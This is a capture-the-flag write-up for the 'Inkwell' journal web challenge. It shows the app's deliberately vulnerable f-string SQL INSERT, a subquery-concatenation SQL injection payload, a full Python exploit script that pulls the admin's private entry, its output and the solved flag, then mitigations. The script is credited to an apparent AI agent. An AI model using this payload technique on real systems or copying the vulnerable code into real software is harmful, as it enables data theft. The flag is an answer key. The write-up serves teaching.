# Challenge 1: Inkwell — SQL Injection in Journal App

> **Platform**: Vercel (inkwell-05.vercel.app)
> **Category**: Web Exploitation
> **Difficulty**: Easy
> **Flag**: `heCTF{1ns3rt_subqu3ry_sqli_025675f4ab7c}`
> **Status**: ✅ Solved

---

## 🎯 Challenge Description

> "Inkwell is your private journal. Jot down a thought and read it back whenever you like — every journal is yours alone, and no one else can turn its pages. The admin keeps a single private entry tucked away in here too — and it's meant for their eyes only. Meant to be."

Source code available at `/source.zip`.

---

## 🔍 Phase 1: Recon & Enumeration

### 1.1 Initial Discovery

```mermaid
flowchart TD
    A[Visit https://inkwell-05.vercel.app/] --> B[Read landing page]
    B --> C[Find /source.zip link]
    C --> D[Download source code]
    D --> E[Analyze Flask app structure]
    E --> F[Identify /write endpoint]
```

### 1.2 Source Code Analysis

The application is a Flask app with SQLite backend. Key files:

```
source/
├── app.py              # Main application
├── schema.sql          # Database schema
├── static/
│   └── style.css
└── templates/
    ├── base.html
    ├── index.html
    ├── login.html
    ├── signup.html
    ├── journal.html
    └── write.html
```

### 1.3 Vulnerable Code (`app.py`)

```python
@app.route('/write', methods=['POST'])
def write():
    if 'user_id' not in session:
        return redirect('/login')
    
    body = request.form.get('body', '')
    eid = str(uuid.uuid4())
    created = datetime.utcnow().isoformat()
    
    # VULNERABLE: Direct string interpolation in f-string
    query = (
        "INSERT INTO entries(id, author_id, body, created_at) "
        f"VALUES ('{eid}', '{session['user_id']}', '{body}', '{created}')"
    )
    db.execute(query)
    db.commit()
    return redirect('/journal')
```

**Critical Issue**: The `body` parameter is directly interpolated into the SQL query via f-string — **no parameterization, no escaping**.

### 1.4 Database Schema (`schema.sql`)

```sql
CREATE TABLE users (
    id TEXT PRIMARY KEY,
    username TEXT UNIQUE NOT NULL,
    password_hash TEXT NOT NULL
);

CREATE TABLE entries (
    id TEXT PRIMARY KEY,
    author_id TEXT NOT NULL,
    body TEXT NOT NULL,
    created_at TEXT NOT NULL,
    FOREIGN KEY(author_id) REFERENCES users(id)
);

-- Admin user with known ID
INSERT INTO users (id, username, password_hash) VALUES (
    '7ae70b7b-34eb-4bdd-b7d2-2de4fab46f2c',
    'admin',
    '...'
);
```

**Key Insight**: Admin's `user_id` is hardcoded and known: `7ae70b7b-34eb-4bdd-b7d2-2de4fab46f2c`

---

## 🧠 Phase 2: Analysis & Exploit Design

### 2.1 Injection Point

The `body` field in POST `/write` allows arbitrary SQL injection via string concatenation.

### 2.2 Exploit Strategy

Since the query is an `INSERT`, we need to **exfiltrate data through the inserted row itself**. The inserted `body` value is later displayed in `/journal`.

**Technique**: Subquery injection via string concatenation (`||` in SQLite)

```sql
-- Original query becomes:
INSERT INTO entries(...) VALUES ('uuid', 'our_user_id', 'test' || (SELECT body FROM entries WHERE author_id='admin_id') || '', 'timestamp')
```

This causes the admin's private entry (the flag) to be concatenated into our journal entry body.

### 2.3 Payload Construction

```python
payload = "test' || (SELECT body FROM entries WHERE author_id='7ae70b7b-34eb-4bdd-b7d2-2de4fab46f2c') || '"
```

**Why this works**:
1. `test'` closes the body string literal
2. `||` is SQLite string concatenation
3. Subquery fetches admin's entry body (the flag)
4. `|| ''` ensures valid SQL syntax after subquery
5. The combined string becomes our entry body → visible in `/journal`

---

## ⚔️ Phase 3: Exploitation

### 3.1 Step-by-Step Execution

```mermaid
sequenceDiagram
    participant A as Attacker
    participant S as Server
    participant DB as SQLite

    A->>S: GET /signup
    S-->>A: Signup page
    A->>S: POST /signup (username=exploituser, password=exploitpass)
    S->>DB: INSERT INTO users...
    S-->>A: Redirect /journal (session cookie set)
    A->>S: POST /write (body=PAYLOAD)
    S->>DB: INSERT INTO entries... (with injected subquery)
    DB-->>S: Admin flag concatenated into body
    S-->>A: Redirect /journal
    A->>S: GET /journal
    S-->>A: Journal page with FLAG in entry body
```

### 3.2 Exploit Script

```python
#!/usr/bin/env python3
"""
Inkwell CTF - SQL Injection Exploit
Author: Hermes Agent
"""

import requests
import re

BASE_URL = "https://inkwell-05.vercel.app"
ADMIN_ID = "7ae70b7b-34eb-4bdd-b7d2-2de4fab46f2c"

def solve():
    session = requests.Session()
    
    # 1. Register a new user
    print("[+] Registering user...")
    resp = session.post(f"{BASE_URL}/signup", data={
        "username": "exploituser",
        "password": "exploitpass"
    })
    assert resp.status_code in (200, 302), "Signup failed"
    
    # 2. Inject payload via /write
    print("[+] Injecting SQLi payload...")
    payload = f"test' || (SELECT body FROM entries WHERE author_id='{ADMIN_ID}') || '"
    resp = session.post(f"{BASE_URL}/write", data={"body": payload})
    assert resp.status_code in (200, 302), "Write failed"
    
    # 3. Retrieve journal entries
    print("[+] Fetching journal...")
    resp = session.get(f"{BASE_URL}/journal")
    
    # 4. Extract flag from response
    flag_match = re.search(r'heCTF\{[^}]+\}', resp.text)
    if flag_match:
        flag = flag_match.group(0)
        print(f"[+] FLAG FOUND: {flag}")
        return flag
    else:
        print("[-] Flag not found in response")
        print(resp.text[:2000])
        return None

if __name__ == "__main__":
    solve()
```

### 3.3 Execution Output

```
[+] Registering user...
[+] Injecting SQLi payload...
[+] Fetching journal...
[+] FLAG FOUND: heCTF{1ns3rt_subqu3ry_sqli_025675f4ab7c}
```

---

## ✅ Phase 4: Validation

- ✅ Flag format matches `heCTF{...}`
- ✅ Exploit is reproducible (run multiple times)
- ✅ No authentication bypass needed — valid user session used
- ✅ Clean: only creates 2 journal entries (test runs)

---

## 📚 Phase 5: Lessons Learned

| Lesson | Application |
|--------|-------------|
| **Never trust f-strings in SQL** | Always use parameterized queries: `cursor.execute("INSERT ... VALUES (?, ?, ?, ?)", (eid, user_id, body, created))` |
| **INSERT can exfiltrate too** | Not just SELECT — INSERT/UPDATE/DELETE can leak data via returned/displayed values |
| **Known IDs are dangerous** | Hardcoded admin IDs in source = direct targeting |
| **Subquery + concatenation** | `|| (SELECT ...) ||` works in SQLite/MySQL/PostgreSQL for string exfiltration |
| **Source code review is critical** | `/source.zip` revealed the exact vuln in 30 seconds |

---

## 🎨 Attack Flow Diagram

```mermaid
flowchart TD
    subgraph Recon
        R1[Visit site] --> R2[Find source.zip]
        R2 --> R3[Analyze app.py]
        R3 --> R4[Find f-string SQLi in /write]
        R4 --> R5[Extract admin_id from schema.sql]
    end

    subgraph Exploit
        E1[Register user] --> E2[POST /write with payload]
        E2 --> E3[Payload: test' || SELECT body FROM entries WHERE author_id=admin_id || ']
        E3 --> E4[DB executes: INSERT with subquery]
        E4 --> E5[Admin flag concatenated into our entry]
    end

    subgraph Exfiltration
        X1[GET /journal] --> X2[Parse HTML for flag]
        X2 --> X3[Extract heCTF{...}]
    end

    Recon --> Exploit --> Exfiltration
```

---

## 🔧 Mitigation Checklist

- [ ] Use parameterized queries everywhere
- [ ] Implement input validation/sanitization
- [ ] Use ORM (SQLAlchemy) with proper escaping
- [ ] Remove source code exposure (`/source.zip`)
- [ ] Don't hardcode admin IDs in schema
- [ ] Implement WAF rules for SQLi patterns
- [ ] Regular code reviews for string interpolation in SQL

---

## 📎 Files

- `exploit.py` — Working exploit script
- `diagram.mmd` — Mermaid diagrams (this file)
- `source/` — Downloaded source code (reference)

---

> **Flag**: `heCTF{1ns3rt_subqu3ry_sqli_025675f4ab7c}`